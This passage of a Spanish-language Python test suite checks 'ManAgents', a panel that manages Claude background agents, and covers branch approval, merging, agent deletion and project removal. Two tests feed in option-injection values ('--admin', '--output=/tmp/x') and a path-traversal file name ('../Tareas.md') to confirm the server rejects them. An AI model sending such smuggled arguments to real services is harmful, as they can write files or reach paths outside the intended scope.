        apunte = self.configuracion.datos / "agentes" / f"{self.CORTO}.json"
        apunte.unlink(missing_ok=True)
        apunte.mkdir()
        with contextlib.redirect_stderr(io.StringIO()):
            self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(self.panel.fusiones.leer(self.CORTO)["paso"], "fusionada")
        self.assertIn("- [x] Tercera, para el agente", (self.notas / "Tareas.md").read_text(encoding="utf-8"))

    def test_con_las_tareas_ilegibles_se_fusiona_y_se_dice_que_no_se_ha_marcado(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        tareas = self.notas / "Tareas.md"
        tareas.unlink()
        tareas.mkdir()
        with contextlib.redirect_stderr(io.StringIO()):
            self.panel.fusiones.paso(self.CORTO)
        estado = self.panel.fusiones.leer(self.CORTO)
        self.assertEqual(estado["paso"], "fusionada")
        self.assertIn("márcala tú", estado["aviso"] or "")
        self.assertEqual(list(tareas.iterdir()), [])

    def test_si_la_tarea_cambio_mientras_tanto_se_fusiona_y_se_dice_que_no_se_ha_marcado(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        tareas = self.notas / "Tareas.md"
        tareas.write_text(tareas.read_text(encoding="utf-8").replace("Tercera, para el agente", "Otra cosa"), encoding="utf-8")
        antes = tareas.read_text(encoding="utf-8")
        self.panel.fusiones.paso(self.CORTO)
        estado = self.panel.fusiones.leer(self.CORTO)
        self.assertEqual((estado["paso"], "márcala tú" in estado["aviso"]), ("fusionada", True))
        self.assertEqual(tareas.read_text(encoding="utf-8"), antes)

    def test_si_no_se_fusiona_ni_conserva_ni_marca_y_se_puede_volver_a_intentar(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        (self.repo / "a.txt").write_text("a medias\n", encoding="utf-8")
        self.aprobar(punta)
        self.panel.fusiones.paso(self.CORTO)
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual((agente["fusion"]["paso"], agente["conservado"]), ("fallida", False))
        self.assertIn("cambios sin commit", agente["fusion"]["motivo"])
        self.assertIn(f"- [ ] {self.AUTO}", (self.notas / "Tareas.md").read_text(encoding="utf-8"))
        self.assertEqual(self.dichos, [("fallida", "Tercera, para el agente")])
        self.git("checkout", "-q", "a.txt")
        self.assertEqual(self.aprobar(punta)[0], 200)
        self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(self.dichos[-1][0], "fusionada")

    def test_solo_se_aprueba_lo_que_se_ha_visto_entero(self):
        base, punta = self.con_rama()
        self.con_git_de_verdad()
        for malo, estado in ((None, 400), ("", 400), (7, 400), (base, 409), ("--admin", 409)):
            with self.subTest(malo):
                self.assertEqual(self.aprobar(malo)[0], estado)
        suelto = self.worktree / "suelto.txt"
        suelto.write_text("x", encoding="utf-8")
        self.assertIn("sin commit", self.aprobar(punta)[1]["error"])
        suelto.unlink()
        self.suyo("De otro, después", fecha="2026-12-21T10:00:00Z", **{"b.txt": "x\n"})
        self.assertIn("después de su sesión", self.aprobar(punta)[1]["error"])
        self.assertIsNone(self.panel.fusiones.leer(self.CORTO))

    def test_no_se_aprueba_lo_de_uno_que_trabaja(self):
        _, punta = self.con_rama(estado="working")
        self.con_git_de_verdad()
        self.assertIn("no ha terminado", self.aprobar(punta)[1]["error"])

    def test_solo_se_aprueba_lo_de_un_agente_de_managents_y_si_hizo_algo(self):
        agente = {"id": self.CORTO, "auto": True, "estado": "terminado"}
        rama = SimpleNamespace(existe=True, base="1a", punta="2b", sin_commit=0, posteriores=0, ilegible=None)
        porque = self.panel._por_que_no_se_aprueba
        self.assertIsNone(porque(agente, rama))
        self.assertIn("que lanza ManAgents", porque({**agente, "auto": False}, rama))
        self.assertIn("ningún commit", porque(agente, SimpleNamespace(**{**vars(rama), "punta": "1a"})))
        for falta in ("existe", "base", "punta"):
            self.assertIn("Su rama ya no está", porque(agente, SimpleNamespace(**{**vars(rama), falta: None})))

    def test_la_puerta_local_del_proyecto_cuenta_solo_si_esta_puesta(self):
        estado = {"proyecto": "Demo", "repo": "yo/demo"}
        suya = guardian.Puerta(reglas.carpeta(self.configuracion), "yo/demo")
        self.assertIsNone(self.panel._puerta_de(estado))
        suya.guardar(activa=True, principal="main", ordenes=["make prueba"])
        self.assertEqual(self.panel._puerta_de(estado).ordenes, ["make prueba"])
        suya.guardar(activa=False)
        self.assertIsNone(self.panel._puerta_de(estado))

    def test_si_github_no_dice_que_exige_no_se_empieza(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        with mock.patch.object(puerta, "situacion", return_value=puerta.Situacion(puerta.NO_SE_SABE, "yo/demo", motivo="sin sesión en gh")):
            estado, datos = self.aprobar(punta)
        self.assertEqual((estado, "sin sesión en gh" in datos["error"]), (409, True))
        self.assertIsNone(self.panel.fusiones.leer(self.CORTO))

    def test_con_un_alias_de_ssh_no_se_ofrece_ni_se_hace_la_mezcla_local(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.git("remote", "add", "origin", "git@trabajo:yo/demo.git")
        de_antes, antes = self.panel.operador.ejecutar, self.git("rev-parse", "HEAD")
        for contesta in (servicios.Resultado(0, "hostname github.com\n", ""), servicios.Resultado(255, "", "Bad configuration option")):
            def ejecutar(orden, contesta=contesta, **mas):
                if orden[0] == "gh":
                    return servicios.Resultado(1, "", "HTTP 401")
                return contesta if orden[0] == "ssh" else de_antes(orden, **mas)

            with self.subTest(contesta.codigo):
                self.panel.operador.ejecutar = ejecutar
                self.assertTrue(self.cambios()[1]["aprobar"]["github"])
                estado, datos = self.aprobar(punta)
                self.assertEqual((estado, (contesta.error or "HTTP 401") in datos["error"]), (409, True), datos)
                self.assertIsNone(self.panel.fusiones.leer(self.CORTO))
        self.assertEqual(self.git("rev-parse", "HEAD"), antes)

    def test_en_un_enterprise_ni_se_ofrece_ni_se_hace_la_mezcla_local(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.git("remote", "add", "origin", "https://ghe.empresa.test/yo/demo.git")
        de_antes, antes, cuenta = self.panel.operador.ejecutar, self.git("rev-parse", "HEAD"), 1

        def ejecutar(orden, **mas):
            if "gh" not in orden[:4]:
                return de_antes(orden, **mas)
            if "auth" in orden:
                return servicios.Resultado(cuenta, "", "")
            dicho = {"defaultBranchRef": {"name": "main"}} if orden[1] == "repo" else [{"type": "required_status_checks"}] if "/rules/" in orden[2] else {}
            return servicios.Resultado(0, json.dumps(dicho), "")

        self.panel.operador.ejecutar = ejecutar
        with mock.patch.object(puerta, "_abrir", return_value={"X-GitHub-Enterprise-Version": "3.22.0"}):
            self.assertTrue(self.cambios()[1]["aprobar"]["github"])
            estado, datos = self.aprobar(punta)
        self.assertEqual((estado, "gh auth login --hostname ghe.empresa.test" in datos["error"]), (409, True), datos)
        self.assertIsNone(self.panel.fusiones.leer(self.CORTO))
        cuenta = 0
        self.assertTrue(self.cambios()[1]["aprobar"]["github"])
        self.assertEqual(self.aprobar(punta)[0], 200)
        estado = self.panel.fusiones.leer(self.CORTO)
        self.assertEqual((estado["caso"], estado["repo"]), (puerta.SERVIDOR, "ghe.empresa.test/yo/demo"))
        self.assertEqual(self.git("rev-parse", "HEAD"), antes)

    def test_con_otro_nombre_de_remoto_se_aprueba_por_el(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.git("remote", "add", "github", "https://github.com/yo/demo.git")
        de_antes = self.panel.operador.ejecutar

        def ejecutar(orden, **mas):
            if orden[0] != "gh":
                return de_antes(orden, **mas)
            dicho = {"defaultBranchRef": {"name": "main"}} if orden[1] == "repo" else [{"type": "required_status_checks"}] if "/rules/" in orden[2] else {}
            return servicios.Resultado(0, json.dumps(dicho), "")

        self.panel.operador.ejecutar = ejecutar
        self.assertTrue(self.cambios()[1]["aprobar"]["github"])
        self.assertEqual(self.aprobar(punta)[0], 200)
        estado = self.panel.fusiones.leer(self.CORTO)
        self.assertEqual((estado["caso"], estado["remoto"], estado["repo"]), (puerta.SERVIDOR, "github", "yo/demo"))

    def test_borrar_el_agente_olvida_su_fusion(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})[0], 200)
        self.assertIsNone(self.panel.fusiones.leer(self.CORTO))

    # ---- Borrar el proyecto mientras algo suyo empieza o sigue ----

    def baja(self, panel=None, proyecto="Demo"):
        """Con otro panel, el borrado lo pide otro ManAgents que tiene los mismos proyectos."""
        self.maquina.responder(["systemctl", "--user", "is-active"], servicios.Resultado(3, "inactive\n", ""))
        if panel is None:
            estado, datos = self.pedir("POST", "/api/baja", {"proyecto": proyecto, "confirmacion": proyecto})
            return estado, datos.get("error", "")
        try:
            panel.borrar_proyecto(proyecto, proyecto)
        except servidor.Fallo as fallo:
            return fallo.estado, fallo.mensaje
        return 200, ""

    def otro_managents(self):
        return servidor.Panel(self.configuracion, operador=self.panel.operador, herramienta=self.panel.herramienta, abiertas=self.abiertas)

    def test_con_una_fusion_en_curso_no_se_borra_el_proyecto_y_al_acabar_si(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        for quien in (None, self.otro_managents()):
            with self.subTest(otro=bool(quien)):
                estado, error = self.baja(quien)
                self.assertEqual((estado, "Se está fusionando el trabajo de un agente: «Tercera, para el agente»" in error), (409, True), error)
        self.assertIn("Se está fusionando", " ".join(self.pedir("GET", "/api/baja?nombre=Demo")[1]["impedimentos"]))
        self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(self.dichos, [("fusionada", "Tercera, para el agente")])
        self.assertEqual(self.baja(), (200, ""))

    def test_dejar_una_fusion_permite_borrar_su_agente_y_su_proyecto(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        dejar = {"proyecto": "Demo", "accion": "dejar", "id": self.CORTO}
        self.assertEqual(self.pedir("POST", "/api/agente", dejar)[0], 409)  # no hay nada que dejar
        self.aprobar(punta)
        borrar = {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO}
        for estado, error in (self.pedir("POST", "/api/agente", borrar), self.baja()):
            self.assertEqual((estado, "Dejar de fusionar" in str(error)), (409, True), error)
        estado, datos = self.pedir("POST", "/api/agente", dejar)
        self.assertEqual((estado, datos["agentes"][0]["fusion"]["paso"], self.dichos), (200, "fallida", []))
        self.assertNotIn("Se está fusionando", " ".join(self.pedir("GET", "/api/baja?nombre=Demo")[1]["impedimentos"]))
        self.assertEqual(self.pedir("POST", "/api/agente", borrar)[0], 200)
        self.assertEqual(self.baja(), (200, ""))

    def test_la_fusion_de_otro_proyecto_no_impide_borrar_este(self):
        self.con_rama()
        self.con_git_de_verdad()
        self.panel.fusiones.empezar("ab12cd34", "Otro", self.repo.parent / "Otro", "una", "1a", "2b", puerta.Situacion(puerta.SIN_GITHUB))
        self.assertEqual(self.baja(), (200, ""))

    def test_la_fusion_se_reconoce_por_la_carpeta_aunque_el_proyecto_cambie_de_nombre(self):
        self.con_rama()
        self.con_git_de_verdad()
        self.panel.fusiones.empezar("ab12cd34", "Como se llamaba", self.repo, "una", "1a", "2b", puerta.Situacion(puerta.SIN_GITHUB))
        self.assertIn("«una»", self.baja()[1])

    def test_si_otro_lo_borra_justo_antes_ya_no_esta(self):
        turno = baja.a_solas

        def tarde(ruta):
            shutil.rmtree(self.notas)
            shutil.rmtree(self.repo)
            return turno(ruta)

        with mock.patch.object(baja, "a_solas", tarde):
            self.assertEqual(self.baja()[0], 404)

    def test_si_el_disco_no_da_turnos_se_trabaja_igual_pero_no_se_borra(self):
        with mock.patch.object(baja.fcntl, "flock", side_effect=OSError(37, "No locks available")):
            self.assertEqual(self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})[0], 200)
            estado, error = self.baja()
        self.assertEqual((estado, "No locks available" in error), (409, True), error)

    def test_si_no_se_puede_leer_una_fusion_no_se_borra(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        suyo = self.configuracion.datos / "fusiones" / f"{self.CORTO}.json"
        suyo.unlink()
        suyo.mkdir()  # está y no se puede leer, también para root
        estado, error = self.baja()
        self.assertEqual((estado, "No se sabe si se está fusionando" in error), (409, True), error)

    def a_medias(self, objeto, metodo, pedir, proyecto="Demo"):
        """Se pide el borrado, desde este ManAgents y desde otro, con lo otro empezado y sin acabar."""
        real, dentro, sigue, dicho = getattr(objeto, metodo), threading.Event(), threading.Event(), []

        def lento(*argumentos, **mas):
            dentro.set()
            sigue.wait(10)
            return real(*argumentos, **mas)

        with mock.patch.object(objeto, metodo, lento):
            hilo = threading.Thread(target=lambda: dicho.append(pedir()))
            hilo.start()
            self.assertTrue(dentro.wait(10))
            try:
                for quien in (None, self.otro_managents()):
                    estado, error = self.baja(quien, proyecto)
                    self.assertEqual((estado, "se está abriendo, lanzando o borrando" in error), (409, True), error)
                self.assertTrue(self.repo.exists() and self.notas.exists())
            finally:
                sigue.set()
                hilo.join()
        return dicho[0][0]

    def test_no_se_borra_con_una_aprobacion_a_medias(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.assertEqual(self.a_medias(puerta, "situacion", lambda: self.aprobar(punta)), 200)
        self.assertTrue(self.panel.fusiones.en_curso(self.CORTO))
        self.assertIn("Se está fusionando", self.baja()[1])

    def test_no_se_borra_mientras_se_lanza_un_agente_se_abre_una_sesion_o_arranca_un_servicio(self):
        linea = next(n for n, una in enumerate((self.notas / "Tareas.md").read_text(encoding="utf-8").splitlines(), 1) if self.AUTO in una)
        self.maquina.responder(["claude", "agents"], servicios.Resultado(0, "[]", ""))
        for objeto, metodo, ruta, datos in (
            (self.panel.herramienta, "lanzar_agente", "/api/agente", {"accion": "lanzar", "linea": linea, "texto": self.AUTO}),
            (self.panel.operador, "arrancar", "/api/servicio", {"servicio": "api", "accion": "arrancar"}),
            (self.abiertas, "abrir", "/api/sesion", {}),
            (self.abiertas, "abrir", "/api/definir", {}),
            (self.abiertas, "abrir", "/api/ficha", {"proyecto": "SinFicha"}),
        ):
            with self.subTest(ruta):
                self.a_medias(objeto, metodo, lambda ruta=ruta, datos=datos: self.pedir("POST", ruta, {"proyecto": "Demo", **datos}), datos.get("proyecto", "Demo"))

    def test_lo_que_se_pide_con_el_borrado_a_medias_espera_y_no_encuentra_el_proyecto(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        real, dentro, sigue, dicho = baja.borrar, threading.Event(), threading.Event(), []

        def lento(*argumentos):
            dentro.set()
            sigue.wait(10)
            return real(*argumentos)

        with mock.patch.object(baja, "borrar", lento):
            hilos = [threading.Thread(target=lambda: dicho.append(("baja", self.baja()[0])))]
            hilos[0].start()
            self.assertTrue(dentro.wait(10))
            hilos.append(threading.Thread(target=lambda: dicho.append(("aprobar", self.aprobar(punta)[0]))))
            hilos[1].start()
            hilos[1].join(0.3)
            self.assertEqual(dicho, [])
            sigue.set()
            for hilo in hilos:
                hilo.join()
        self.assertEqual(sorted(dicho), [("aprobar", 404), ("baja", 200)])
        self.assertIsNone(self.panel.fusiones.leer(self.CORTO))

    def test_si_el_proyecto_no_se_encuentra_al_acabar_su_fusion_se_avisa_igual(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        with mock.patch.object(self.panel, "_buscar", side_effect=servidor.Fallo(409, "su ficha no se puede leer")):
            self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(self.dichos, [("fusionada", "Tercera, para el agente")])
        self.assertIn("márcala tú", self.panel.fusiones.leer(self.CORTO)["aviso"])

    def test_solo_se_ensenan_los_ficheros_y_los_commits_que_calcula_el_servidor(self):
        base, punta = self.con_rama()
        self.assertEqual(self.cambios(ruta="b.txt", base=base, punta=punta)[0], 404)
        self.assertEqual(self.cambios(ruta="a.txt", base=punta, punta=base)[0], 409)
        self.assertEqual(self.cambios(ruta="a.txt", base="--output=/tmp/x", punta=punta)[0], 409)
        self.assertEqual(self.cambios(ruta="a.txt", base=base)[0], 400)
        self.assertEqual(self.cambios(id="b67bcced")[0], 404)
        self.assertEqual(self.de_guardado("../Tareas.md")[0], 404)

    def test_mientras_trabaja_sus_cambios_avanzan(self):
        base, punta = self.con_rama(estado="working")
        self.assertEqual(self.cambios()[1]["punta"], punta)
        otra = self.suyo("Otro suyo", **{"b.txt": "x\n"})
        self.assertEqual(self.cambios()[1]["punta"], otra)
        estado, datos = self.cambios(ruta="a.txt", base=base, punta=punta)
        self.assertEqual((estado, "ha cambiado" in datos["error"]), (409, True))

    def test_conservado_se_siguen_viendo_con_la_rama_borrada_y_sin_su_agente(self):
        base, punta = self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(self.conservar()[0], 200)
        fichero = Path(self.apunte()["informe"]).name
        self.sin_rama()
        por_agente = self.cambios()
        self.hay()
        self.transcripcion.unlink()
        for quien, (estado, datos) in (("agente", por_agente), ("sin agente", self.cambios()), ("guardado", self.de_guardado(fichero))):
            with self.subTest(quien):
                self.assertEqual((estado, datos["rama"], datos["base"], datos["punta"], datos["aviso"]), (200, self.RAMA, base, punta, None))
                self.assertEqual([f["ruta"] for f in datos["ficheros"]], ["a.txt", "canción.txt"])
        self.assertEqual(self.de_guardado(fichero, ruta="a.txt", base=base, punta=punta)[1]["trozos"][0]["lineas"][1], ["+", None, 2, "dos"])

    def test_conservado_no_cambia_aunque_su_sesion_siga(self):
        _, punta = self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.conservar()
        self.suyo("Al retomarla", fecha="2026-12-20T10:20:00Z", **{"b.txt": "x\n"})
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:21:00.000Z"}) + "\n")
        datos = self.cambios()[1]
        self.assertEqual((datos["punta"], datos["commits"], datos["posteriores"]), (punta, 1, 1))

    def test_al_acabar_ensenan_los_commits_de_su_informe_aunque_llegue_otro_enseguida(self):
        _, punta = self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")  # escribe el borrador
        otra = self.suyo("Justo después", fecha="2026-12-20T10:03:00Z", **{"b.txt": "x\n"})
        datos = self.cambios()[1]
        self.assertEqual((datos["punta"], datos["commits"], datos["posteriores"]), (punta, 1, 1))
        self.assertIn(f"punta: {punta}\n", self.borrador().read_text(encoding="utf-8"))
        self.borrador().unlink()  # sin borrador, el margen sí lo cuenta: la prueba de arriba distingue
        datos = self.cambios()[1]
        self.assertEqual((datos["punta"], datos["commits"], datos["posteriores"]), (otra, 2, 0))
        self.assertIn(f"punta: {otra}\n", self.borrador().read_text(encoding="utf-8"))

    def test_si_se_retoma_y_acaba_ensenan_tambien_lo_nuevo(self):
        self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        otra = self.suyo("Al retomarla", fecha="2026-12-20T10:20:00Z", **{"b.txt": "x\n"})
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:21:00.000Z"}) + "\n")
        datos = self.cambios()[1]
        self.assertEqual((datos["punta"], datos["commits"], datos["posteriores"]), (otra, 2, 0))

    def test_sin_sus_commits_en_el_repo_lo_dice(self):
        self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.conservar()
        self.sin_rama()
        self.git("reflog", "expire", "--expire=now", "--all")
        self.git("gc", "-q", "--prune=now")
        estado, datos = self.cambios()
        self.assertEqual((estado, datos["punta"], datos["ficheros"]), (200, None, []))
        self.assertIn("Git ya no tiene los commits", datos["aviso"])

    def sin_apuntar(self, ruta):
        """Como los dejaba ManAgents antes: sin rama ni commits en la cabecera."""
        texto = re.sub(r"(?m)^(rama|base|punta): .*\n", "", ruta.read_text(encoding="utf-8"))
        ruta.write_text(texto.replace("Pasan las pruebas", "DE ANTES"), encoding="utf-8")

    def test_un_borrador_de_antes_gana_los_commits_sin_rehacerse(self):
        _, punta = self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.sin_apuntar(self.borrador())
        self.conservar()
        guardado = Path(self.apunte()["informe"]).read_text(encoding="utf-8")
        self.assertIn(f"punta: {punta}\n", guardado)
        self.assertIn("DE ANTES", guardado)

    def test_un_conservado_de_antes_usa_su_agente_y_sin_el_lo_explica(self):
        _, punta = self.con_rama()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.conservar()
        ruta = Path(self.apunte()["informe"])
        self.sin_apuntar(ruta)
        self.assertEqual(self.de_guardado(ruta.name)[1]["punta"], punta)
        self.hay()
        estado, datos = self.de_guardado(ruta.name)
        self.assertEqual((estado, datos["punta"]), (200, None))
        self.assertIn("No consta de qué commit salió la rama", datos["aviso"])

    def test_mientras_trabaja_un_borrador_ilegible_no_quita_sus_cambios(self):
        base, punta = self.con_rama(estado="working")
        self.borrador().write_text("---\nrama: otra\n---\n", encoding="utf-8")
        como_siempre = self.cambios()
        de_vuelta = self.ilegible(self.borrador())
        self.assertEqual(self.cambios(), como_siempre)  # mientras trabaja mandan los de su sesión, así que no falta nada
        self.assertEqual((como_siempre[1]["base"], como_siempre[1]["punta"], como_siempre[1]["aviso"]), (base, punta, None))
        self.assertEqual(self.cambios(ruta="a.txt", base=base, punta=punta)[1]["trozos"][0]["lineas"][1], ["+", None, 2, "dos"])
        self.transcripcion.unlink()
        estado, datos = self.cambios()  # sin su sesión, los commits solo podían estar ahí
        self.assertEqual(estado, 500)
        self.assertTrue(datos["error"].startswith(f"No se puede leer {self.borrador()}: "), datos)
        de_vuelta()
        self.assertEqual(self.cambios()[0], 200)

    def retomado(self, estado):
        """Conservado con un commit y retomado después, con otro. Devuelve (base, el conservado, el último)."""
        base, punta = self.con_rama()
        self.listar()
        self.assertEqual(self.conservar()[0], 200)
        otra = self.suyo("Al retomarla", fecha="2026-12-20T10:20:00Z", **{"b.txt": "x\n"})
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:21:00.000Z"}) + "\n")
        sesion = self.sesion(sessionId=OTRO_ID, state=estado)
        if estado != "working":
            del sesion["pid"]
        self.hay(sesion)
        return base, punta, otra

    def test_con_su_informe_conservado_ilegible_salen_los_de_su_sesion_y_se_dice(self):
        for estado_del_agente in ("working", "done"):
            with self.subTest(estado_del_agente):
                self.setUp()
                base, punta, otra = self.retomado(estado_del_agente)
                ruta = Path(self.apunte()["informe"])
                self.assertEqual((self.cambios()[1]["punta"], self.cambios()[1]["aviso"]), (punta, None))
                de_vuelta = self.ilegible(ruta)
                self.borrador().write_text(f"---\nbase: {base}\npunta: {punta}\n---\n", encoding="utf-8")  # atrasado: manda su sesión
                estado, datos = self.cambios()
                self.assertEqual((estado, datos.get("base"), datos.get("punta")), (200, base, otra), datos)
                self.assertEqual([f["ruta"] for f in datos["ficheros"]], ["a.txt", "b.txt", "canción.txt"])
                self.assertTrue(
                    datos["aviso"].startswith(f"Estos commits pueden no ser los que apuntó su informe. No se puede leer {ruta}: "), datos)
                self.assertEqual(self.cambios(ruta="b.txt", base=base, punta=otra)[0], 200)
                # No se sabe qué se dio por bueno al conservarlo: no se fusiona otra cosa.
                self.assertFalse(datos["aprobar"]["puede"])
                self.assertEqual(self.aprobar(otra)[0], 409)
                if estado_del_agente == "done":
                    self.assertTrue(datos["aprobar"]["porque"].startswith(f"No se puede leer {ruta}: "), datos)
                de_vuelta()
                self.assertEqual((self.cambios()[1]["punta"], self.cambios()[1]["aviso"]), (punta, None))

    def test_con_su_informe_conservado_ilegible_y_sin_su_sesion_se_dice_cual_es(self):
        for estado_del_agente in ("working", "done", None):  # None: ya no está en la lista
            with self.subTest(estado_del_agente):
                self.setUp()
                self.retomado(estado_del_agente or "done")
                if estado_del_agente is None:
                    self.hay()
                self.transcripcion.unlink()
                ruta = Path(self.apunte()["informe"])
                self.ilegible(ruta)
                respuestas = [self.cambios(), self.de_guardado(ruta.name)]
                self.maquina.responder(["claude", "agents"], servicios.Resultado(1, "", "no contesta"))
                respuestas.append(self.cambios())
                for estado, datos in respuestas:
                    self.assertEqual(estado, 500)
                    self.assertTrue(datos["error"].startswith(f"No se puede leer {ruta}: "), datos)

    def test_con_el_de_la_boveda_ilegible_valen_los_commits_de_su_borrador(self):
        base, punta = self.con_rama()
        self.listar()
        ruta = Path(self.apunte()["informe"])
        ruta.parent.mkdir(exist_ok=True)
        ruta.write_text("de antes", encoding="utf-8")
        self.ilegible(ruta)
        self.transcripcion.unlink()
        for quien in ("en la lista", "ya no está"):
            with self.subTest(quien):
                estado, datos = self.cambios()
                self.assertEqual((estado, datos.get("base"), datos.get("punta")), (200, base, punta), datos)
                self.assertIn(f"No se puede leer {ruta}", datos["aviso"])
            self.hay()

    def test_sin_su_agente_y_con_su_apunte_y_su_borrador_ilegibles_vale_el_conservado(self):
        base, punta = self.con_rama()
        self.listar()
        self.conservar()
        self.hay()
        self.ilegible(self.ruta_del_apunte())
        self.borrador().mkdir()
        estado, datos = self.cambios()
        self.assertEqual((estado, datos.get("base"), datos.get("punta"), datos.get("aviso")), (200, base, punta, None), datos)

    @unittest.skipIf(os.geteuid() == 0, "root lee también lo que no tiene permiso")
    def test_sin_permiso_para_leer_sus_informes_tambien_salen_sus_cambios(self):
        _, _, otra = self.retomado("working")
        ruta = Path(self.apunte()["informe"])
        self.borrador().write_text("---\nrama: otra\n---\n", encoding="utf-8")
        for cual in (ruta, self.borrador()):
            cual.chmod(0)
            self.addCleanup(cual.chmod, 0o644)
        estado, datos = self.cambios()
        self.assertEqual((estado, datos.get("punta")), (200, otra), datos)
        self.assertIn(f"No se puede leer {ruta}: ", datos["aviso"])

    def test_unos_informes_que_no_son_utf_8_se_leen_y_mandan_igual(self):
        _, punta, _ = self.retomado("working")
        ruta = Path(self.apunte()["informe"])
        ruta.write_bytes(ruta.read_bytes() + b"\n\xff\xfe\x81 ma\xf1ana\n")
        self.borrador().write_bytes(b"\xff\xfe\x00")
        datos = self.cambios()[1]
        self.assertEqual((datos["punta"], datos["aviso"]), (punta, None))

    def test_los_cambios_son_solo_de_los_agentes_que_lanza_managents(self):
        self.hay(self.sesion(name="Errores backend", state="done"))
        self.assertEqual(self.cambios()[0], 409)

    # ---- Borrar un agente ----

    def borrar_agente(self, identificador=None):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": identificador or self.CORTO})

    def test_borrar_un_agente_quita_su_sesion_su_conversacion_y_su_borrador_y_deja_lo_conservado(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.conservar()
        self.maquina.responder(["claude", "rm"], servicios.Resultado(0, f"removed {self.CORTO}\n", ""))
        afirmaciones = Path(self.apunte()["afirmaciones"])
        self.assertTrue(afirmaciones.is_file())
        estado, datos = self.borrar_agente()
        self.assertEqual(estado, 200)
        self.assertEqual([paso["orden"] for paso in self.maquina.lanzadas(["claude", "rm"])], [["claude", "rm", self.CORTO]])
        self.assertFalse(self.transcripcion.exists())
        self.assertFalse(afirmaciones.exists())
        self.assertFalse(self.borrador().exists())
        nombre = Path(self.apunte()["informe"]).name
        self.assertEqual(self.en_la_boveda(), [nombre, nombre.removesuffix(".md") + ".registro.md"])
        self.assertIn("agentes", datos)

    def test_un_agente_que_termino_pero_sigue_vivo_se_para_antes_de_borrarlo(self):
        self.acabado(*self.PRUEBAS, self.FIN)
        self.hay(self.sesion(sessionId=OTRO_ID, state="done"))  # con su `pid`: terminó y sigue esperando
        self.maquina.responder(["claude", "rm"], servicios.Resultado(0, "", ""))
        self.assertEqual(self.borrar_agente()[0], 200)
        ordenes = [paso["orden"][:2] for paso in self.maquina.ordenes if paso["orden"][:2] in (["claude", "stop"], ["claude", "rm"])]
        self.assertEqual(ordenes, [["claude", "stop"], ["claude", "rm"]])

    def test_no_se_borra_un_agente_que_trabaja(self):
        self.acabado(*self.PRUEBAS, estado="working")
        estado, datos = self.borrar_agente()
        self.assertEqual(estado, 409)
        self.assertIn("trabajando", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])
        self.assertTrue(self.transcripcion.is_file())

    def test_si_claude_rm_no_lo_borra_su_conversacion_y_su_borrador_se_quedan(self):
        self.acabado(*self.PRUEBAS, self.FIN)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.maquina.responder(["claude", "rm"], servicios.Resultado(1, "", "No background session with that id\n"))
        estado, datos = self.borrar_agente()
        self.assertEqual(estado, 409)
        self.assertIn("No background session", datos["error"])
        self.assertTrue(self.transcripcion.is_file())
        self.assertTrue(self.borrador().is_file())

    def test_no_se_borra_una_sesion_en_segundo_plano_que_no_es_del_proyecto(self):
        self.assertEqual(self.borrar_agente("b67bcced")[0], 404)
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])

    def test_una_sesion_que_no_lanzo_managents_no_tiene_informe(self):
        self.hay(self.sesion(name="Errores backend"))
        estado, _ = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual(estado, 409)


class PaginaQueSeVa(ConServidor):
    """La página corta conexiones sin avisar: al recargar, al cerrar la pestaña o si el navegador
    descarta una petición de `vigilar` que aún espera. No es un fallo de ManAgents y no se cuenta en
    su terminal; un fallo de verdad, sí."""

    def setUp(self):
        super().setUp()
        self.terminal = io.StringIO()
        parche = mock.patch("sys.stderr", self.terminal)
        parche.start()
        self.addCleanup(parche.stop)
        self.atendidas = threading.Semaphore(0)
        cerrar = self.servidor.shutdown_request

        def contar(peticion):  # lo último que hace el servidor con cada conexión
            cerrar(peticion)
            self.atendidas.release()

        self.servidor.shutdown_request = contar

    def conectar(self, inicio):
